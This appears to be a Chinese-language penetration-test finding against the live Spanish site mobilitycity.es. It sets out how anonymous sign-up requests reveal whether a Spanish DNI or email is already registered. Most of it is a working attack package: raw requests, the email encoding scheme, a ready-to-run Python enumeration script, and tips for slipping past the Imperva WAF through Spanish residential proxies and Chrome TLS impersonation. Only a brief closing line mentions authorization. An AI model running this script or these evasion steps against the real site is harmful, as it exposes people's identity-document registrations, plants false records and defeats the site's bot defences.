# Mobility City（Fundación Ibercaja）/forms/inscripcion-mobility/ 匿名建号 + DNI/邮箱存在性 oracle

来源：task#7 / finding_id=612（2026-11-09，verdict=verified）
证据目录：/opt/artex/data/tasks/7/i17106b/（reg_resp1.json、reg_resp_C_12345679S.json、reg_resp_E_dup_same.json、reg_resp_B_22222222J.json、login_resp_ok_pw.json）

## 0. 前置条件

1. **出口**：西班牙住宅 IP（region-ES）。非 ES / 机房 IP 直接被 Imperva 拦，现象是 8xx~9xx 字节的 `_Incapsula_Resource` 挑战页或 B16 —— 不要据此判定接口不存在。
2. **客户端指纹**：`curl_cffi` 的 `impersonate="chrome131"`（或真实浏览器 TLS）。裸 `requests`/`urllib` 常被 TLS 指纹挡。
3. **自控邮箱**（无需可读，只用于接收激活信）+ **校验位合法的西班牙 DNI/NIE**。
   校验位不对会回 `{"validationOK":"N","validationMessage":"{NIFNIE_tbxDocumento}"}`，不要误判为不存在。
4. 先访问一次 `https://www.mobilitycity.es/registro/` 预热，再取表单 token。

## 1. 取表单 CSRF_TOKEN（证明匿名可进入 FormPostWorkflow 引擎）

```
GET /forms/inscripcion-mobility/ HTTP/1.1
Host: www.mobilitycity.es
X-Requested-With: xmlhttprequest
Accept: */*
Referer: https://www.mobilitycity.es/registro/

HTTP/1.1 200
{"CSRF_TOKEN":"<50 位十六进制>"}
```

## 2. 匿名提交建号（关键：tbxMail 必须是 `b` 前缀的二进制分块编码）

`tbxMail` 不是明文邮箱，编码规则：把邮箱每 4 个字符分块，每块里每个字符转 8 位二进制后拼接，块之间用 `-` 连接，整体加 `b` 前缀。
例：`ab@c` → `b0110000101100010-0100000001100011`。

```python
def binenc(s):
    ch = [s[i:i+4] for i in range(0, len(s), 4)]
    return 'b' + '-'.join(''.join(format(ord(c), '08b') for c in x) for x in ch)
```

请求：

```
POST /forms/inscripcion-mobility/ HTTP/1.1
Host: www.mobilitycity.es
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Requested-With: xmlhttprequest
Origin: https://www.mobilitycity.es
Referer: https://www.mobilitycity.es/registro/

ajaxRequest=SEND_FORM&xmlhttp=true&params={"data":{"CSRF_TOKEN":"<token>","tbxNombre":"Probe","tbxApellido":"Qa","tbxDocumento":"12345679S","tbxFechaNacimiento":"01/01/1990","tbxCodigoPostal":"28001","tbxMail":"b<二进制编码>","tbxPassword":"<REDACTED>","tbxPasswordConfirmacion":"<REDACTED>","tbxAuthAutomatizedData":"on","tbxGrdprEmail":"on"},"modalID":null,"onTimeoutGoToOK":false,"functionResponse":null}
```

响应（成功落库，状态=待邮箱激活）：

```
HTTP/1.1 200
{"idFormWorkflow":83,"accessToken":"<token>","validationOK":"S","validationMessage":null,"responseData":null}
```

## 3. 存在性 oracle 判据

对同一 DNI 或同一邮箱再提交一次（新 token、同结构）：

| 回显 validationMessage | 含义 |
|---|---|
| `El número de documento <DNI> ha sido utilizada en otro proceso de registro que está pendiente de activación. Revise su correo electrónico.` | 该 DNI 已处于待激活注册流程 |
| `Ya existe un usuario con el número de documento <DNI>.` | 该 DNI 已是（已激活的）会员账号 |
| `La dirección de correo <邮箱> ha sido utilizada en otro proceso de registro que está pendiente de activación…` | 该邮箱已处于待激活流程 |
| `{NIFNIE_tbxDocumento}` | DNI 校验位不合法（格式错误，不是「不存在」） |
| `validationOK":"S"` | 该 DNI/邮箱此前不存在 —— 注意这次已经真的建了一条待激活记录 |

即：**validationOK=S → 不存在（并写入）；N + 上述文案 → 存在**。2 个请求（1 次 S 判定新值 + 1 次复投确认）即可定一个 DNI。

## 4. 阴性结论：拿不到会话

```
POST /forms/valida-registro-usuario-mobility/ HTTP/1.1
Content-Type: application/x-www-form-urlencoded

ajaxRequest=SEND_FORM&xmlhttp=true&params={"data":{"CSRF_TOKEN":"<token>","tbxLogin":"<邮箱>","tbxPassword":"<REDACTED>"},"modalID":null,"onTimeoutGoToOK":false,"functionResponse":null}

HTTP/1.1 200
{"idFormWorkflow":79,"accessToken":"…","validationOK":"N","WSMessage":"Usuario NO válido"}   ← 无 Set-Cookie
```

即：自助注册的记录必须邮件激活后才能登录，接口不返回会话，**不能**据此接管已有账号。若要再往下走，只能尝试邮箱侧（自控邮箱收激活信），属于另一条路径。

## 5. 现成脚本

```python
# -*- coding: utf-8 -*-
# 用法: BASE=https://www.mobilitycity.es PROXY=http://user:pass@host:port \
#       python3 mobilitycity_inscripcion_oracle.py <DNI> <邮箱>
import os, sys, json, time
from curl_cffi import requests as creq

BASE = os.environ.get("BASE", "https://www.mobilitycity.es")
PX   = os.environ.get("PROXY")           # region-ES 住宅出口，必须带
DNI  = sys.argv[1]
MAIL = sys.argv[2]
PW   = "<REDACTED>"

S = creq.Session(impersonate="chrome131",
                 proxies={"http": PX, "https": PX} if PX else None,
                 timeout=40)
H = {"Accept": "*/*", "Accept-Language": "es-ES,es;q=0.9",
     "X-Requested-With": "xmlhttprequest",
     "Origin": BASE, "Referer": BASE + "/registro/"}

def binenc(s):
    ch = [s[i:i+4] for i in range(0, len(s), 4)]
    return 'b' + '-'.join(''.join(format(ord(c), '08b') for c in x) for x in ch)

# warm-up（拿 Imperva cookie）
S.get(BASE + "/registro/", headers={"Accept": "text/html",
      "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0"},
      allow_redirects=False)
time.sleep(1.0)

tok = json.loads(S.get(BASE + "/forms/inscripcion-mobility/",
                       headers=H, allow_redirects=False).content)["CSRF_TOKEN"]

data = {"CSRF_TOKEN": tok, "tbxNombre": "Probe", "tbxApellido": "Qa",
        "tbxDocumento": DNI, "tbxFechaNacimiento": "01/01/1990",
        "tbxCodigoPostal": "28001", "tbxMail": binenc(MAIL),
        "tbxPassword": PW, "tbxPasswordConfirmacion": PW,
        "tbxAuthAutomatizedData": "on", "tbxGrdprEmail": "on"}
params = {"data": data, "modalID": None,
          "onTimeoutGoToOK": False, "functionResponse": None}

h = dict(H); h["Content-Type"] = "application/x-www-form-urlencoded; charset=UTF-8"
r = S.post(BASE + "/forms/inscripcion-mobility/", headers=h,
           data={"ajaxRequest": "SEND_FORM", "xmlhttp": "true",
                 "params": json.dumps(params, ensure_ascii=False)},
           allow_redirects=False)
print(r.status_code, r.text)
# validationOK=S → 不存在（本次已写入）; N + "pendiente de activación" / "Ya existe" → 存在
```

## 6. 失败时的常见原因

- **拿到 8xx~9xx 字节 HTML / `_Incapsula_Resource`**：出口不是 ES 住宅 IP，或 TLS 指纹不像浏览器。换 region-ES 住宅出口 + `impersonate="chrome131"`。
- **一直 `{"validationOK":"N","validationMessage":"{NIFNIE_tbxDocumento}"}`**：DNI 校验位不合法。西班牙 DNI 校验字母由 mod-23 表确定，不要用 11111111H 这类随手值。
- **`validationMessage` 为空但 N**：`tbxMail` 没做二进制编码 / 少了 `tbxGrdprEmail`；编码成明文邮箱会被表单校验丢弃。
- **复投时提示 token 失效**：每个 POST 前都要重新 GET 取新 `CSRF_TOKEN`（token 一次性）。
- **期望直接登录**：不会成功，记录处于待激活态，登录恒 `Usuario NO válido`；要拿会话只能走邮件激活链路。

## 7. 风险边界

- 匿名可在目标侧写入「待激活会员记录」（有数据污染副作用），并据此枚举 DNI / 邮箱是否已注册。
- 不能接管已有账号、不能绕过邮件激活，因此定级 low（info-leak：未授权写入 + 用户枚举）。
- 批量枚举前请确认授权范围；不要对真实客户 DNI 大量投递，避免制造大量虚假待激活记录。